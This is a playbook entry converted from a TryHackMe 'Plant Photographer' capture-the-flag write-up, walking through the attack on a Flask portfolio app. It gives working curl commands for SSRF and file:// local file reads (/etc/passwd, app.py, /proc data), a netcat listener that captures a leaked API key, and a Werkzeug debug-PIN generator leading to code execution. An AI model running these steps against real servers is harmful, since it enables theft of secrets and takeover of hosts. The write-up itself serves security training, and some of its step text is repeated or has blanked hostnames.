---
id: challenge-plant-photographer-1c3b57
name: Plant Photographer
description: Jay built a Flask portfolio for plant photography. The application exposes a document download feature, an admin panel restricted to localhost, and a Werkzeug debug console protected by a PIN. Objectives: Recover the leaked API key Access the admin-only content Achieve RCE and read the final flag file
category: web
triggers: [plant photographer, ssrf, tryhackme, plant, photographer]
tools: [nmap, gobuster, feroxbuster, curl, netcat, python, strings, file, docker]
artifacts: [.pdf, .txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: elyasuuuuu-write-up-278d27e91d77
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Plant Photographer

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `elyasuuuuu-write-up-278d27e91d77.json` (`TECH-432BE9EF6AFFFA77`)
**Source validation:** `imported`

## When to use

- Plant Photographer
- ssrf
- TryHackMe

## Steps

### 1. Nmap

Typical results include HTTP on port 80 serving the Flask application.

```bash
nmap -sC -sV
```

### 2. Directory enumeration

Gobuster (or Feroxbuster) discovers hidden routes on the web server: The download endpoint builds requests like: The presence of a user-controlled server parameter immediately suggests Server-Side Request Forgery (SSRF) as a primary attack vector.

```bash
feroxbuster -u http:///
```

### 3. Directory enumeration (command 2)

Gobuster (or Feroxbuster) discovers hidden routes on the web server: The download endpoint builds requests like: The presence of a user-controlled server parameter immediately suggests Server-Side Request Forgery (SSRF) as a primary attack vector.

```bash
/download?server=secure-file-storage.com:8087&id=75482342
```

### 4. Initial access — SSRF header leak (Question 1)

The /download endpoint uses pycurl: Method A — Netcat listener Start a listener on your attack machine: Trigger the application to connect back: The ? before &id=1 is important: pycurl treats it as the end of the URL, while Flask still parses id=1. The incoming request exposes the X-API-KEY header. Method B — LFI of app.py Submit the recovered API key on TryHackMe.

```python
crl.setopt(crl.URL, server + '/public-docs-k057230990384293/' + filename)
crl.setopt(crl.HTTPHEADER, ['X-API-KEY: '])
```

### 5. Initial access — SSRF header leak (Question 1) (command 2)

The /download endpoint uses pycurl: Method A — Netcat listener Start a listener on your attack machine: Trigger the application to connect back: The ? before &id=1 is important: pycurl treats it as the end of the URL, while Flask still parses id=1. The incoming request exposes the X-API-KEY header. Method B — LFI of app.py Submit the recovered API key on TryHackMe.

```bash
nc -lvnp 8080
```

### 6. Initial access — SSRF header leak (Question 1) (command 3)

The /download endpoint uses pycurl: Method A — Netcat listener Start a listener on your attack machine: Trigger the application to connect back: The ? before &id=1 is important: pycurl treats it as the end of the URL, while Flask still parses id=1. The incoming request exposes the X-API-KEY header. Method B — LFI of app.py Submit the recovered API key on TryHackMe.

```bash
curl "http:///download?server=http://:8080?&id=1"
```

### 7. Admin section (Question 2)

Because /admin is localhost-only, SSRF to the internal service is required: Alternatively, read the PDF directly via LFI: Submit the flag found inside the PDF on TryHackMe.

```bash
curl -s "http:///download?server=http://127.0.0.1:8087/admin%23&id=1" -o flag.pdf
strings flag.pdf
```

### 8. Admin section (Question 2) (command 2)

Because /admin is localhost-only, SSRF to the internal service is required: Alternatively, read the PDF directly via LFI: Submit the flag found inside the PDF on TryHackMe.

```bash
curl -s "http:///download?server=file:///usr/src/app/private-docs/flag.pdf%23&id=1" -o flag.pdf
```

### 9. LFI via `file://` and URL fragments

pycurl always appends /public-docs-k057230990384293/{id}.pdf to the URL. A URL fragment (%23 = #) truncates the path so arbitrary local files can be read: Useful reads for PIN cracking and further exploitation:

```bash
file:///etc/passwd%23&id=1
→ pycurl reads file:///etc/passwd
```

### 10. LFI via `file://` and URL fragments (command 2)

pycurl always appends /public-docs-k057230990384293/{id}.pdf to the URL. A URL fragment (%23 = #) truncates the path so arbitrary local files can be read: Useful reads for PIN cracking and further exploitation:

```bash
curl "http:///download?server=file:///etc/passwd%23&id=1"
curl "http:///download?server=file:///usr/src/app/app.py%23&id=1"
curl "http:///download?server=file:///sys/class/net/eth0/address%23&id=1"
curl "http:///download?server=file:///proc/self/cgroup%23&id=1"
```

### 11. Crack Werkzeug 0.16.0 PIN

Version 0.16.0 uses MD5 (not SHA1 like newer releases). Public PIN components: username: root modname: flask.app appname: Flask filepath: /usr/local/lib/python3.10/site-packages/flask/app.py Private components (unique per deployment): MAC address of eth0 (decimal) machine-id from /proc/self/cgroup (Docker container ID after the last /) Reference script (adapt MAC and cgroup values to your instance): Open http:///console, enter the PIN, and execute Python in the debugger.

```python
import hashlib

probably_public_bits = [
    "root",
    "flask.app",
    "Flask",
    "/usr/local/lib/python3.10/site-packages/flask/app.py",
]

private_bits = [
    str(int("XX:XX:XX:XX:XX:XX".replace(":", ""), 16)),  # your MAC
    "",                        # from /proc/self/cgroup
]

h = hashlib.md5()
for bit in probably_public_bits + private_bits:
    if bit:
        h.update(bit.encode())
h.update(b"cookiesalt")
h.update(b"pinsalt")
num = f"{int(h.hexdigest(), 16):09d}"[:9]
pin = "-".join([num[:3], num[3:6], num[6:]])
print("PIN:", pin)
```

### 12. Read the final flag

Or establish a reverse shell from the console for interactive access.

```python
import os
print(os.popen('ls /usr/src/app').read())
print(open('/usr/src/app/flag-982374827648721338.txt').read())
```

## Placeholders to review

`HTTPHEADER`, `KEY`, `MAC`, `PIN`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
